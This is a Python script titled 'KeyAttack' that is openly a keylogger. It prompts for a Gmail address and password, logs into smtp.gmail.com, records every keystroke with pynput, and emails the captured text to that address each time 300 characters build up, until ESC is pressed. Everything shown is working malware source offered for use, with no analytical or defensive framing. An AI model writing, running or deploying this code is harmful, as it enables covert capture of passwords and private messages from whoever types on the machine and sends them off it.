import itertools
import threading
import time
import sys
import stdiomask
import smtplib, ssl
from pynput.keyboard import Key, Listener

print('''
 ██ ▄█▀▓█████ ▓██   ██▓    ▄▄▄      ▄▄▄█████▓▄▄▄█████▓ ▄▄▄       ▄████▄   ██ ▄█▀
 ██▄█▒ ▓█   ▀  ▒██  ██▒   ▒████▄    ▓  ██▒ ▓▒▓  ██▒ ▓▒▒████▄    ▒██▀ ▀█   ██▄█▒
▓███▄░ ▒███     ▒██ ██░   ▒██  ▀█▄  ▒ ▓██░ ▒░▒ ▓██░ ▒░▒██  ▀█▄  ▒▓█    ▄ ▓███▄░
▓██ █▄ ▒▓█  ▄   ░ ▐██▓░   ░██▄▄▄▄██ ░ ▓██▓ ░ ░ ▓██▓ ░ ░██▄▄▄▄██ ▒▓▓▄ ▄██▒▓██ █▄
▒██▒ █▄░▒████▒  ░ ██▒▓░    ▓█   ▓██▒  ▒██▒ ░   ▒██▒ ░  ▓█   ▓██▒▒ ▓███▀ ░▒██▒ █▄
▒ ▒▒ ▓▒░░ ▒░ ░   ██▒▒▒     ▒▒   ▓▒█░  ▒ ░░     ▒ ░░    ▒▒   ▓▒█░░ ░▒ ▒  ░▒ ▒▒ ▓▒
░ ░▒ ▒░ ░ ░  ░ ▓██ ░▒░      ▒   ▒▒ ░    ░        ░      ▒   ▒▒ ░  ░  ▒   ░ ░▒ ▒░
░ ░░ ░    ░    ▒ ▒ ░░       ░   ▒     ░        ░        ░   ▒   ░        ░ ░░ ░
░  ░      ░  ░ ░ ░              ░  ░                        ░  ░░ ░      ░  ░
               ░ ░                                              ░
''')


done = False

def animate():
    for c in itertools.cycle(['          ', '█         ', '▓█        ', '▒▓█       ', '░▒▓█      ', ' ░▒▓█     ', '  ░▒▓█    ', '   ░▒▓█   ', '    ░▒▓█  ', '     ░▒▓█ ', '      ░▒▓█', '       ░▒▓', '        ░▒', '         ░', '          ']):
        if done:
            break
        sys.stdout.write('\rLoading...   ' + c)
        sys.stdout.flush()
        time.sleep(0.1)
    sys.stdout.write('\rDone!             \n')

t = threading.Thread(target=animate)
t.start()

time.sleep(2)
done = True
t.join()

# Email setup
port = 465
email = input('Enter your email address: ')
password = stdiomask.getpass(prompt="Password: ", mask='*')
context = ssl.create_default_context()
server = smtplib.SMTP_SSL('smtp.gmail.com', port, context=context)
server.login(email, password)
print("Login successful. Keylogger is now running. Press ESC to stop.")

# Logger
full_log = ''
word = ''
email_char_limit = 300


def on_press(key):
    global word, full_log

    if key == Key.space or key == Key.enter:
        word += ' '
        full_log += word
        word = ''
        if len(full_log) >= email_char_limit:
            send_log()
            full_log = ''
    elif key == Key.shift_l or key == Key.shift_r:
        return
    elif key == Key.backspace:
        word = word[:-1]
    elif key == Key.esc:
        if full_log or word:
            full_log += word
            send_log()
        server.quit()
        return False
    else:
        char = f'{key}'
        char = char.strip("'")
        word += char


def send_log():
    try:
        message = f"Subject: KeyAttack Log\n\n{full_log}"
        server.sendmail(email, email, message)
    except Exception as e:
        print(f"\n[Error sending email]: {e}")


with Listener(on_press=on_press) as listener:
    listener.join()
